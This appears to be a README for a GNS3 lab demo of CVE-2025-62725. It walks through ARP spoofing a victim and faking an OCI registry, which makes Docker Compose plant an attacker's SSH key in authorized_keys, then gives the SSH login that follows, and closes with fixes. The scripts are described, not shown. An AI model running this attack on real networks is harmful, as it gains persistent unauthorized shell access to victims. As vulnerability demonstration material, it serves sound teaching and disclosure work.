# CVE-2025-62725: GNS3 Demo

**Docker Compose OCI Resolver: MITM SSH Key Injection**

An attacker positioned as MITM between Alice and the OCI registry intercepts Docker Compose's unencrypted communication and injects an SSH key into the victim machine, without any static scanner detecting it.

## GNS3 project

The full GNS3 project (topology, appliances, disk images) is available on Google Drive:

[Download GNS3 project](https://drive.google.com/file/d/1olWFDnEbQLLe24RE1CddJ00YV7KWue1g/view?usp=sharing)

Once downloaded, import it into GNS3:

1. Open GNS3
2. **File → Import portable project**
3. Select the downloaded `.gns3project` file
4. GNS3 will extract the topology, appliances, and disk images automatically
5. Start all nodes and proceed with the phases below

## Attack scripts

| File | Role |
|------|------|
| `attack.py` | Entry point, spawns two threads: one running the ARP spoof loop, one starting the malicious registry |
| `arp_spoof.py` | Poisons Alice's ARP cache, redirects HTTP traffic to Darth |
| `malicious_registry.py` | Flask server that mimics the OCI registry and serves a crafted manifest |

**Flow:** Darth positions himself between Alice and `10.0.0.5`. When Docker Compose fetches OCI configs over plain HTTP, the fake server responds with a payload that writes `darth_key.pub` into Alice's `~/.ssh/authorized_keys`.

## Phase 0: Normal operation (before the attack)

**On the registry node**, verify the registry is up:
```bash
docker ps
```

**On Alice**, confirm connectivity and that no key is present:
```bash
cd initech-project/
docker compose ps
```

## Phase 1: Preparation

**On Alice:**
```bash
cat ~/.ssh/authorized_keys     # empty output, no key
ip neigh                       # note the MAC address of the registry (10.0.0.5)
```

## Phase 2: Attack

**On Darth (first):**
```bash
sudo python3 ~/attack/attack.py
```

Darth starts ARP poisoning and the fake registry, waiting for requests from Alice.

**On Alice (after Darth is listening):**
```bash
ip neigh                       # the registry (10.0.0.5) now shows Darth's MAC — ARP poisoning confirmed
docker compose ps
```

Docker Compose resolves OCI configs from the registry over plain HTTP. The traffic goes through Darth, who serves the malicious payload.

## Phase 3: Verify

**On Alice:**
```bash
cat ~/.ssh/authorized_keys
# ssh-rsa AAAA... darth@initech-attack
```

**On Darth:**
```bash
ssh -i ~/attack/darth_key ubuntu@10.0.0.10
```

Darth gets an interactive shell on Alice with no password.

## Notes on 404 warnings

While the attack is running, Alice's terminal may show log lines like:

```
INFO[0000] fetch failed after status: 404 Not Found host=10.0.0.5
```

These are **expected and harmless**. After receiving the malicious manifest, Docker Compose verifies each blob by asking the registry: *"does a manifest with this digest also exist?"* The correct answer is 404 — it is a blob, not a manifest. Docker Compose receives the 404, accepts it, and falls back to reading the blob content from the inline `data` field already present in the manifest. The attack proceeds normally.


## Fix

- Update Docker Compose to a patched version
- Use HTTPS for the OCI registry (TLS prevents the MITM from serving a fake response)
